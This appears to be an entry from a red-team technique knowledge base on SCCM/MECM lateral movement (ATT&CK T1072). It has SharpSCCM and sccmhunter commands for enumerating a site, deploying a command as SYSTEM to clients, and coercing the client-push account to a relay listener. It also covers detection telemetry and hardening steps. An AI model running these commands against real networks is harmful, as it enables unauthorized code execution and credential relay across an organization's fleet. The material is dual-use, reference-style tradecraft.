---
id: LM-SCCM-LATERAL
title: "SCCM / MECM Lateral Movement"
category: lateral-movement
attack: ["T1072"]
platforms: ["windows", "ad"]
tags: ["sccm", "mecm", "cmpivot", "software-deployment", "configmgr"]
tools: ["sharpsccm", "sccmhunter", "powershell"]
risk: high
---
# SCCM / MECM Lateral Movement

> **ATT&CK:** T1072 · **Category:** Lateral Movement · **Platforms:** windows, ad · **OPSEC risk:** high

## Overview

Microsoft Endpoint Configuration Manager (SCCM / MECM / ConfigMgr) pushes software and scripts across the fleet, so an operator who reaches it can execute code on many clients at once — a true force multiplier. On an engagement you first locate the management point and site code, then, with deployment rights (a 'Full Administrator'/Application Administrator role, or relayed client-push credentials), deploy an application that runs a command as SYSTEM, or run CMPivot queries to collect data from clients at scale. A common path is coercing the SCCM client-push installation account — frequently local admin on every client — and relaying it for domain-wide reach.

## Commands

```bash
# Discover the management point and site code from a domain-joined host (reads local WMI/registry).
SharpSCCM.exe local site-info --no-banner
# Enumerate devices and collections through the management point to choose targets (note each device's ResourceID).
SharpSCCM.exe get devices
SharpSCCM.exe get collections
# Deploy an application that runs a command on the named device as SYSTEM (requires deployment rights).
SharpSCCM.exe exec -d <DEVICE> -p "C:\Windows\System32\cmd.exe /c <COMMAND>"
# Run a CMPivot query (KQL entity, e.g. OS) against a client by ResourceID via the AdminService REST API — read-only data collection at scale (get ResourceID from 'get devices').
SharpSCCM.exe invoke admin-service -r <RESOURCEID> -q "OS"
# Trigger SCCM client-push so the (often local-admin) push account authenticates to your ntlmrelayx listener (see LM-NTLM-RELAY).
SharpSCCM.exe invoke client-push -t <RELAY_LISTENER>
# Python alternative: enumerate SCCM infrastructure via LDAP, then interact with the SMS Provider AdminService as an administrative user.
python3 sccmhunter.py find -u <USER> -p '<PASSWORD>' -d <DOMAIN> -dc-ip <DC>
python3 sccmhunter.py admin -u <USER> -p '<PASSWORD>' -ip <SMSPROVIDER>
```

## Detection & OPSEC

SCCM actions leave trails in ConfigMgr's own logs — on clients, execmgr.log, CcmExec/PolicyAgent, scripts.log and CAS.log; on the site server, SMS Provider audit status messages and database writes. Creating collections, applications, or scripts generates audit status messages and is directly visible to SOCs that monitor ConfigMgr, especially command-line application deployments, new CMPivot queries (CMPivot.log on clients plus AdminService request logs) and Run Script activity (separate script-approval/audit). On targets, the CcmExec service (SYSTEM) spawning cmd.exe/powershell.exe shows in Security 4688 / Sysmon 1 — parent CcmExec->shell is a behavioral tell — and CMPivot runs via WmiPrvSE on the client. Client-push coercion generates NTLM auth (4624 type 3) from the push account to the attacker and SMB relay noise. Moderately detectable where SCCM telemetry is watched, but effectively invisible to teams that do not monitor ConfigMgr.

## Remediation

Harden SCCM per Microsoft and SpecterOps 'Misconfiguration Manager' guidance. Disable NTLM for client push (require Kerberos), add the site server to Protected Users, and enable Enhanced HTTP/PKI (HTTPS) with SMB signing and Extended Protection on the management point to defeat relay. Remove the client-push installation account's local-admin rights or replace it with a least-privilege, non-reused account, and enable automatic site-wide client push only when required. Restrict Full Administrator / Application Administrator / Run Script (CMPivot) roles via RBAC, require script approval, and enable script signing. Monitor ConfigMgr audit status messages for new collections/applications/scripts and command-line deployments, alert on CcmExec spawning shells, and treat the SCCM hierarchy as Tier-0.

## References

- https://attack.mitre.org/techniques/T1072/
- https://github.com/Mayyhem/SharpSCCM
- https://github.com/subat0mik/Misconfiguration-Manager

